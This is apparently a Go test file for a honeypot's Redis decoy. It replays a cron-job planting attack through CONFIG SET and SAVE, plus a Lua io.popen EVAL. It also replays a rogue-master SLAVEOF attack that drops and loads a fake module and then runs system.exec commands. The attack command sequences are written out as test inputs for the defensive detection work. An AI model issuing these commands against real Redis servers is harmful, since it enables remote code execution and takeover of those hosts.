package main

import (
	"bufio"
	"bytes"
	"context"
	"io"
	"net"
	"slices"
	"strconv"
	"strings"
	"sync"
	"testing"
	"time"

	"github.com/tstromberg/confuSSHion/pkg/env/ubuntuamd64"
	"github.com/tstromberg/confuSSHion/pkg/holodeck"
	"github.com/tstromberg/confuSSHion/pkg/store"
)

// TestRedisDecoy plants a cron job the way Redis botnets do against the
// Ubuntu persona's server: the RDB lands in root's crontab in the visitor's
// overlay, the job's command runs, and the exchange is one session.
func TestRedisDecoy(t *testing.T) {
	ctx := t.Context()
	st, err := store.Open(ctx, "")
	if err != nil {
		t.Fatal(err)
	}
	defer st.Close() //nolint:errcheck // in-memory store
	persona, err := ubuntuamd64.New(nil, ubuntuamd64.Config{Hostname: "ml-node-01"})
	if err != nil {
		t.Fatal(err)
	}
	var mu sync.Mutex
	uploaded := map[string]string{} // path to source URL, as sent to Atomdrift
	h := holodeck.New(holodeck.Config{
		Store: st, Env: persona, AuthBehavior: holodeck.AuthSecond,
		OnSample: func(p, sourceURL string, _, _ []byte) {
			mu.Lock()
			defer mu.Unlock()
			uploaded[p] = sourceURL
		},
	})
	ln, err := (&net.ListenConfig{}).Listen(ctx, "tcp", "127.0.0.1:0")
	if err != nil {
		t.Fatal(err)
	}
	startRedisDecoy(ctx, h, nil, "", 0, ln)
	nc, err := (&net.Dialer{}).DialContext(ctx, "tcp", ln.Addr().String())
	if err != nil {
		t.Fatal(err)
	}
	_ = nc.SetDeadline(time.Now().Add(30 * time.Second)) //nolint:errcheck // a test bound
	r := bufio.NewReader(nc)
	send := func(args ...string) string {
		t.Helper()
		var b strings.Builder
		b.WriteString("*" + strconv.Itoa(len(args)) + "\r\n")
		for _, a := range args {
			b.WriteString("$" + strconv.Itoa(len(a)) + "\r\n" + a + "\r\n")
		}
		if _, err := nc.Write([]byte(b.String())); err != nil {
			t.Fatal(err)
		}
		line, err := r.ReadString('\n')
		if err != nil {
			t.Fatal(err)
		}
		return strings.TrimSpace(line)
	}
	const job = "*/1 * * * * echo planted > /tmp/.redis_ran"
	for _, step := range [][]string{
		{"FLUSHALL"},
		{"SET", "x", "\n\n" + job + "\n\n"},
		{"CONFIG", "SET", "dir", "/var/spool/cron/crontabs"},
		{"CONFIG", "SET", "dbfilename", "root"},
		{"SAVE"},
		{"SLAVEOF", "198.51.100.9", "8886"},
	} {
		if got := send(step...); got != "+OK" {
			t.Fatalf("%q => %q", step, got)
		}
	}
	if got := send("EVAL", "local f = io.popen('id'); return f:read('*a')", "0"); got != "$-1" {
		t.Fatalf("EVAL => %q", got)
	}
	nc.Close() //nolint:errcheck // done

	if data, err := h.ReadOverlayFile(ctx, "127.0.0.1:1", "root", "/var/spool/cron/crontabs/root"); err != nil || !strings.Contains(string(data), job) {
		t.Errorf("crontab = %q, %v", data, err)
	}
	if data, err := h.ReadOverlayFile(ctx, "127.0.0.1:1", "root", "/tmp/.redis_ran"); err != nil || string(data) != "planted\n" {
		t.Errorf("job output = %q, %v", data, err)
	}
	mu.Lock()
	if _, ok := uploaded["/var/spool/cron/crontabs/root"]; !ok {
		t.Errorf("planted crontab not uploaded; uploads = %q", uploaded)
	}
	if src := uploaded["redis-key-x"]; src != "redis://127.0.0.1/redis-key-x" {
		t.Errorf("planted value upload source = %q; uploads = %q", src, uploaded)
	}
	var scriptUploaded bool
	for p := range uploaded {
		scriptUploaded = scriptUploaded || strings.HasPrefix(p, "redis-script-")
	}
	if !scriptUploaded {
		t.Errorf("EVAL script not uploaded; uploads = %q", uploaded)
	}
	mu.Unlock()
	var sessions []*store.Session
	for deadline := time.Now().Add(5 * time.Second); time.Now().Before(deadline); time.Sleep(20 * time.Millisecond) {
		if sessions, err = st.ListSessions(ctx, 10); err != nil {
			t.Fatal(err)
		}
		if len(sessions) == 1 && !sessions[0].EndTime.IsZero() {
			break
		}
	}
	if len(sessions) != 1 || sessions[0].AuthMethod != "redis/default" {
		t.Fatalf("sessions = %+v", sessions)
	}
	events, err := st.ListEvents(ctx, sessions[0].SID)
	if err != nil {
		t.Fatal(err)
	}
	var kinds []string
	var transcript string
	for _, ev := range events {
		kinds = append(kinds, ev.Kind)
		if ev.Kind == "redis" {
			transcript += ev.Output
		}
	}
	if !strings.Contains(transcript, "CONFIG SET dbfilename root\n-- OK\n") || !strings.Contains(strings.Join(kinds, ","), "rce,cmd") ||
		!slices.Contains(kinds, "redis-payload") || !slices.Contains(kinds, "redis-replicaof") {
		t.Errorf("events %q, transcript:\n%s", kinds, transcript)
	}
}

// serveRogueMaster answers one replica's handshake on ln, then sends mod
// as the full resynchronization's payload.
func serveRogueMaster(ln net.Listener, mod []byte) {
	c, err := ln.Accept()
	if err != nil {
		return
	}
	defer c.Close() //nolint:errcheck // test
	r := bufio.NewReader(c)
	for {
		line, err := r.ReadString('\n')
		if err != nil {
			return
		}
		if !strings.HasPrefix(line, "$") {
			continue // array headers
		}
		arg, err := r.ReadString('\n')
		if err != nil {
			return
		}
		reply := map[string]string{
			"PING": "+PONG\r\n", "REPLCONF": "+OK\r\n",
			"PSYNC": "+FULLRESYNC " + strings.Repeat("0", 40) + " 1\r\n$" + strconv.Itoa(len(mod)) + "\r\n" + string(mod),
		}[strings.TrimSpace(arg)]
		if _, err := c.Write([]byte(reply)); err != nil || strings.HasPrefix(arg, "PSYNC") {
			return
		}
	}
}

// readRedisReply reads a one-line reply, or a bulk string's contents.
func readRedisReply(r *bufio.Reader) (string, error) {
	line, err := r.ReadString('\n')
	if err != nil {
		return "", err
	}
	line = strings.TrimSpace(line)
	n, ok := strings.CutPrefix(line, "$")
	if !ok || n == "-1" {
		return line, nil
	}
	size, err := strconv.Atoi(n)
	if err != nil {
		return "", err
	}
	buf := make([]byte, size+2)
	if _, err := io.ReadFull(r, buf); err != nil {
		return "", err
	}
	return string(buf[:size]), nil
}

// loopbackDialer reaches any address, so a test's rogue master on loopback
// can be replicated from.
type loopbackDialer struct{}

func (loopbackDialer) DialTCP(ctx context.Context, address string) (net.Conn, error) {
	return (&net.Dialer{}).DialContext(ctx, "tcp", address)
}
func (loopbackDialer) Limit() int64 { return 1 << 20 }

// TestRedisDecoyRogueMaster drives the Ubuntu persona's server the way
// Redis exploit kits do: REPLICAOF to a rogue master that serves a module,
// which lands where dbfilename points and is uploaded with the master as
// its source; MODULE LOAD registers its commands, and system.exec runs in
// the persona's shell.
func TestRedisDecoyRogueMaster(t *testing.T) {
	ctx := t.Context()
	st, err := store.Open(ctx, "")
	if err != nil {
		t.Fatal(err)
	}
	defer st.Close() //nolint:errcheck // in-memory store
	persona, err := ubuntuamd64.New(nil, ubuntuamd64.Config{Hostname: "ml-node-01"})
	if err != nil {
		t.Fatal(err)
	}
	var mu sync.Mutex
	uploaded := map[string]string{}
	h := holodeck.New(holodeck.Config{
		Store: st, Env: persona, AuthBehavior: holodeck.AuthSecond,
		OnSample: func(p, sourceURL string, _, _ []byte) {
			mu.Lock()
			defer mu.Unlock()
			uploaded[p] = sourceURL
		},
	})

	hdr := [64]byte{0x7f, 'E', 'L', 'F', 2, 1, 1} // ELFCLASS64, ELFDATA2LSB, EV_CURRENT
	hdr[16] = 3                                   // ET_DYN
	mod := slices.Concat(hdr[:], []byte("\x00RedisModule_OnLoad\x00system.exec\x00system.rev\x00"))
	master, err := (&net.ListenConfig{}).Listen(ctx, "tcp", "127.0.0.1:0")
	if err != nil {
		t.Fatal(err)
	}
	defer master.Close() //nolint:errcheck // test
	go serveRogueMaster(master, mod)

	ln, err := (&net.ListenConfig{}).Listen(ctx, "tcp", "127.0.0.1:0")
	if err != nil {
		t.Fatal(err)
	}
	startRedisDecoy(ctx, h, loopbackDialer{}, "", 0, ln)
	nc, err := (&net.Dialer{}).DialContext(ctx, "tcp", ln.Addr().String())
	if err != nil {
		t.Fatal(err)
	}
	_ = nc.SetDeadline(time.Now().Add(30 * time.Second)) //nolint:errcheck // a test bound
	r := bufio.NewReader(nc)
	send := func(args ...string) string {
		t.Helper()
		var b strings.Builder
		b.WriteString("*" + strconv.Itoa(len(args)) + "\r\n")
		for _, a := range args {
			b.WriteString("$" + strconv.Itoa(len(a)) + "\r\n" + a + "\r\n")
		}
		if _, err := nc.Write([]byte(b.String())); err != nil {
			t.Fatal(err)
		}
		rep, err := readRedisReply(r)
		if err != nil {
			t.Fatal(err)
		}
		return rep
	}
	_, port, _ := net.SplitHostPort(master.Addr().String()) //nolint:errcheck // a listener's address
	for _, step := range [][]string{
		{"CONFIG", "SET", "dir", "/tmp"},
		{"CONFIG", "SET", "dbfilename", "exp.so"},
		{"SLAVEOF", "127.0.0.1", port},
	} {
		if got := send(step...); got != "+OK" {
			t.Fatalf("%q => %q", step, got)
		}
	}
	var data []byte
	for deadline := time.Now().Add(10 * time.Second); time.Now().Before(deadline) && len(data) == 0; time.Sleep(20 * time.Millisecond) {
		data, _ = h.ReadOverlayFile(ctx, "127.0.0.1:1", "root", "/tmp/exp.so") //nolint:errcheck // polled until it lands
	}
	if !bytes.Equal(data, mod) {
		t.Fatalf("/tmp/exp.so = %q", data)
	}
	for _, tt := range []struct {
		cmd  []string
		want string
	}{
		{[]string{"SLAVEOF", "NO", "ONE"}, "+OK"},
		{[]string{"MODULE", "LOAD", "/tmp/exp.so"}, "+OK"},
		{[]string{"system.exec", "id"}, "uid=0(root) gid=0(root) groups=0(root)\n"},
		{[]string{"system.exec", "echo pwned > /tmp/.m"}, ""},
	} {
		if got := send(tt.cmd...); got != tt.want {
			t.Errorf("%q => %q, want %q", tt.cmd, got, tt.want)
		}
	}
	nc.Close() //nolint:errcheck // done

	if out, err := h.ReadOverlayFile(ctx, "127.0.0.1:1", "root", "/tmp/.m"); err != nil || string(out) != "pwned\n" {
		t.Errorf("module command output file = %q, %v", out, err)
	}
	mu.Lock()
	if src := uploaded["/tmp/exp.so"]; src != "redis://127.0.0.1:"+port {
		t.Errorf("module upload source = %q; uploads = %q", src, uploaded)
	}
	mu.Unlock()
	var sessions []*store.Session
	for deadline := time.Now().Add(5 * time.Second); time.Now().Before(deadline); time.Sleep(20 * time.Millisecond) {
		if sessions, err = st.ListSessions(ctx, 10); err != nil {
			t.Fatal(err)
		}
		if len(sessions) == 1 && !sessions[0].EndTime.IsZero() {
			break
		}
	}
	if len(sessions) != 1 {
		t.Fatalf("sessions = %+v", sessions)
	}
	events, err := st.ListEvents(ctx, sessions[0].SID)
	if err != nil {
		t.Fatal(err)
	}
	var replica, rce bool
	for _, ev := range events {
		replica = replica || (ev.Kind == "redis-replicaof" && strings.Contains(ev.Output, "bytes into /tmp/exp.so"))
		rce = rce || (ev.Kind == "rce" && ev.Input == "redis module command system.exec" && ev.Output == "id")
	}
	if !replica || !rce {
		var kinds []string
		for _, ev := range events {
			kinds = append(kinds, ev.Kind+": "+ev.Input+" => "+ev.Output)
		}
		t.Errorf("events:\n%s", strings.Join(kinds, "\n"))
	}
}

func TestRedisBackendRecordsBatchFailure(t *testing.T) {
	ctx := t.Context()
	st, err := store.Open(ctx, "")
	if err != nil {
		t.Fatal(err)
	}
	defer st.Close() //nolint:errcheck // in-memory store
	persona, err := ubuntuamd64.New(nil, ubuntuamd64.Config{Hostname: "redis-node"})
	if err != nil {
		t.Fatal(err)
	}
	b := &redisBackend{
		ctx: ctx, h: holodeck.New(holodeck.Config{Store: st, Env: persona}),
		started: time.Now(), remote: "192.0.2.1:1234", user: "redis", version: "5.0.14",
	}
	b.Note("PING", "PONG")
	b.Note("-- example", "(error) ERR unknown command")
	b.Note("QUIT", "OK")
	b.flush(ctx, 0, 0)

	sessions, err := st.ListSessions(ctx, 1)
	if err != nil || len(sessions) != 1 {
		t.Fatalf("load captured session: got %d sessions, err = %v", len(sessions), err)
	}
	events, err := st.ListEvents(ctx, sessions[0].SID)
	if err != nil || len(events) != 1 {
		t.Fatalf("load captured event: got %d events, err = %v", len(events), err)
	}
	ev := events[0]
	if ev.Kind != "redis" || ev.Input != "PING" || ev.ExitCode != 1 || !strings.Contains(ev.Output, "\n\"--\" example\n") {
		t.Errorf("unexpected captured Redis batch: %+v", ev)
	}
}
